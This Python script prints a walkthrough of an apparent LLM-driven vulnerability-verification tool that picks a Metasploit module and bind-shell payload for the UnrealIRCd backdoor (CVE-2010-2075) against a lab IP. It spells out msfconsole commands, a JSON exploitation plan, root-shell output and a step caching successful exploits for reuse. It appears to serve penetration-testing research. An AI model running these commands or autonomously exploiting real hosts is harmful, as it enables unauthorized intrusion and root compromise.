#!/usr/bin/env python3
"""
Step-by-step trace of how LLM chooses Metasploit modules and payloads
for CVE-2010-2075 (UnrealIRCd Backdoor) based on real scan data.
"""

def demonstrate_llm_decision_process():
    """Show the complete LLM decision-making process"""
    
    print("=" * 80)
    print("STEP-BY-STEP: LLM MODULE AND PAYLOAD SELECTION PROCESS")
    print("=" * 80)
    
    # Step 1: Parse scan data
    print("\n📊 STEP 1: NESSUS SCAN DATA ANALYSIS")
    print("-" * 50)
    print("From VMScan_4efwal.nessus, the LLM sees:")
    print("""
CVE ID: CVE-2010-2075
Target: 192.168.187.129:6667
Service: irc (UnrealIRCd)
Severity: CRITICAL
CVSS Score: 10.0 (Critical)
Description: The remote IRC server is a version of UnrealIRCd with a backdoor 
             that allows an attacker to execute arbitrary code on affected host.
Metasploit Module: UnrealIRCD 3.2.8.1 Backdoor Command Execution
Exploit Available: TRUE
Exploit Framework Metasploit: TRUE
""")
    
    # Step 2: LLM analyzes vulnerability
    print("\n🧠 STEP 2: LLM VULNERABILITY ANALYSIS")
    print("-" * 50)
    print("The LLM processes this information and determines:")
    print("""
✓ CRITICAL severity (CVSS 10.0) = IMMEDIATE THREAT
✓ Port 6667/tcp = IRC service confirmed
✓ UnrealIRCd = Specific vulnerable software
✓ Backdoor vulnerability = Direct RCE potential
✓ Metasploit module available = Exploitable
✓ Functional exploit maturity = High success probability
""")
    
    # Step 3: Query Metasploit for modules
    print("\n🔍 STEP 3: METASPLOIT MODULE SEARCH")
    print("-" * 50)
    print("LLM via CVEVerifier._generate_plan() calls:")
    print("msf_tool.search_modules('CVE-2010-2075')")
    print()
    print("Metasploit returns available modules:")
    print("""
[1] exploit/unix/irc/unreal_ircd_3281_backdoor
    Name: UnrealIRCD 3.2.8.1 Backdoor Command Execution
    Description: This module exploits a malicious backdoor that was added to
                 the UnrealIRCd 3.2.8.1 download package. The backdoor
                 allows remote command execution.
    Rank: excellent
    Disclosure Date: 2010-06-12
    Platform: Unix
    Arch: cmd
    Required: None
""")
    
    # Step 4: LLM decision making
    print("\n⚡ STEP 4: LLM EXPLOITATION PLAN GENERATION")
    print("-" * 50)
    print("Using PromptTemplates.plan_exploitation(), the LLM analyzes:")
    print("""
TARGET ANALYSIS:
- Service: irc on port 6667 ✓ MATCHES CVE requirements
- Software: UnrealIRCd ✓ MATCHES vulnerable version  
- Backdoor present ✓ DIRECT RCE VECTOR
- Metasploit module available ✓ EXPLOITABLE

ATTACK VECTOR SELECTION:
1. nmap_scan → NOT NEEDED (service already confirmed)
2. metasploit_exploit → OPTIMAL CHOICE
3. patch_check → NOT NEEDED (exploiting directly)

MODULE SELECTION LOGIC:
✓ exploit/unix/irc/unreal_ircd_3281_backdoor = PERFECT MATCH
✓ Platform: Unix = Matches target OS
✓ Rank: excellent = High success rate
✓ Required: None = No additional setup
✓ Backdoor type = Direct command execution
""")
    
    # Step 5: Payload selection
    print("\n🎯 STEP 5: PAYLOAD SELECTION STRATEGY")
    print("-" * 50)
    print("LLM considers payload options based on vulnerability type:")
    print("""
VULNERABILITY TYPE: Backdoor Command Execution
TARGET PLATFORM: Unix
ATTACK GOAL: Remote Code Execution

PAYLOAD CANDIDATES:
1. generic/shell_reverse_tcp - Classic reverse shell
2. generic/shell_bind_tcp - Bind shell (preferred for stability)
3. cmd/unix/reverse_bash - Unix-specific reverse shell
4. cmd/unix/bind_netcat - Netcat bind shell

SELECTION: generic/shell_bind_tcp
REASONING:
✓ Bind shell = More reliable than reverse (no firewall issues)
✓ Generic = Compatible with Unix backdoor
✓ TCP = Stable connection protocol
✓ No LHOST required = Simpler configuration
""")
    
    # Step 6: Parameter configuration
    print("\n⚙️  STEP 6: PARAMETER CONFIGURATION")
    print("-" * 50)
    print("LLM generates exact Metasploit commands:")
    print("""
MODULE CONFIGURATION:
msf6 > use exploit/unix/irc/unreal_ircd_3281_backdoor
msf6 exploit(unix/irc/unreal_ircd_3281_backdoor) > set RHOSTS 192.168.187.129
msf6 exploit(unix/irc/unreal_ircd_3281_backdoor) > set RPORT 6667
msf6 exploit(unix/irc/unreal_ircd_3281_backdoor) > set PAYLOAD generic/shell_bind_tcp
msf6 exploit(unix/irc/unreal_ircd_3281_backdoor) > set LPORT 4444
msf6 exploit(unix/irc/unreal_ircd_3281_backdoor) > exploit

JSON PLAN GENERATED:
{
  "tool": "metasploit_exploit",
  "params": {
    "module": "exploit/unix/irc/unreal_ircd_3281_backdoor",
    "target": "192.168.187.129",
    "port": 6667,
    "payload": "generic/shell_bind_tcp"
  },
  "rationale": "UnrealIRCd backdoor allows direct command execution. Using bind shell for reliability.",
  "expected_result": "Shell session established with command execution capabilities"
}
""")
    
    # Step 7: Execution process
    print("\n🚀 STEP 7: METASPLOIT EXECUTION PROCESS")
    print("-" * 50)
    print("Via MetasploitTool.execute(), the system:")
    print("""
1. CONNECTS to Metasploit RPC (127.0.0.1:55553)
2. LOADS module: exploit/unix/irc/unreal_ircd_3281_backdoor
3. SETS parameters:
   - RHOSTS = 192.168.187.129
   - RPORT = 6667
   - PAYLOAD = generic/shell_bind_tcp
4. EXECUTES exploit module
5. MONITORS for session establishment
6. CAPTURES output and session info
""")
    
    # Step 8: Real execution results
    print("\n📈 STEP 8: EXPECTED EXECUTION RESULTS")
    print("-" * 50)
    print("If exploitation succeeds, CVEVerifier._check_exploit_patterns() looks for:")
    print("""
SUCCESS PATTERNS:
✓ "session X opened" → Session established
✓ "shell opened" → Interactive shell obtained  
✓ "[+] command" → Command execution successful
✓ "uid=0(root)" → Root privileges gained
✓ "bind shell" → Bind shell active

EXAMPLE SUCCESS OUTPUT:
[*] 192.168.187.129:6667 - Connecting to UnrealIRCd backdoor...
[*] 192.168.187.129:6667 - Sending malicious command...
[+] 192.168.187.129:6667 - Backdoor responded successfully
[*] 192.168.187.129:6667 - Command shell session 1 opened
[+] Session 1 created in the background
uid=0(root) gid=0(root) groups=0(root)
""")
    
    # Step 9: LLM evaluation
    print("\n🎖️  STEP 9: LLM RESULT EVALUATION")
    print("-" * 50)
    print("Using PromptTemplates.evaluate_result_enhanced(), LLM assesses:")
    print("""
EVIDENCE ANALYSIS:
✓ Session opened = EXPLOITATION SUCCESSFUL
✓ uid=0(root) = ROOT ACCESS OBTAINED  
✓ Command execution = RCE ACHIEVED
✓ Bind shell = PERSISTENT ACCESS

VERDICT CALCULATION:
- Root access + session = COMPROMISED (highest success level)
- Confidence: 98% (excellent evidence)
- Access level: ROOT
- Persistence: SHELL

FINAL JSON RESULT:
{
  "verdict": "COMPROMISED",
  "confidence": 98,
  "evidence": [
    "Session 1 opened via UnrealIRCd backdoor",
    "Root privileges obtained (uid=0(root))",
    "Interactive shell access established",
    "Command execution confirmed"
  ],
  "access_level": "ROOT",
  "persistence": "SHELL"
}
""")
    
    # Step 10: RAG learning
    print("\n💾 STEP 10: RAG LEARNING AND CACHING")
    print("-" * 50)
    print("Successful exploitation is stored in RAG for future:")
    print("""
RAG ENTRY CREATED:
- CVE ID: CVE-2010-2075
- Verified Module: exploit/unix/irc/unreal_ircd_3281_backdoor
- Success Rate: 98%
- Target Pattern: UnrealIRCd on port 6667
- Payload: generic/shell_bind_tcp
- Result: COMPROMISED with ROOT access

FUTURE BENEFITS:
✓ Next CVE-2010-2075 → Instant module selection
✓ Similar IRC backdoors → Module recommendation
✓ Payload selection → Bind shell preference
✓ Success prediction → High confidence
""")
    
    print("\n" + "=" * 80)
    print("🎯 COMPLETE FLOW SUMMARY")
    print("=" * 80)
    print("""
1. SCAN → CVE-2010-2075 on 192.168.187.129:6667 (UnrealIRCd)
2. ANALYZE → Critical RCE vulnerability with Metasploit module
3. SEARCH → Find exploit/unix/irc/unreal_ircd_3281_backdoor
4. PLAN → Use metasploit_exploit with bind shell payload
5. CONFIGURE → Set RHOSTS, RPORT, PAYLOAD parameters
6. EXECUTE → Run Metasploit module via RPC
7. DETECT → Pattern matching confirms session opened
8. EVALUATE → LLM judges COMPROMISED with ROOT access
9. LEARN → Store successful pattern in RAG cache

RESULT: Complete system compromise achieved through intelligent
LLM-driven module selection and payload configuration.
""")

if __name__ == "__main__":
    demonstrate_llm_decision_process()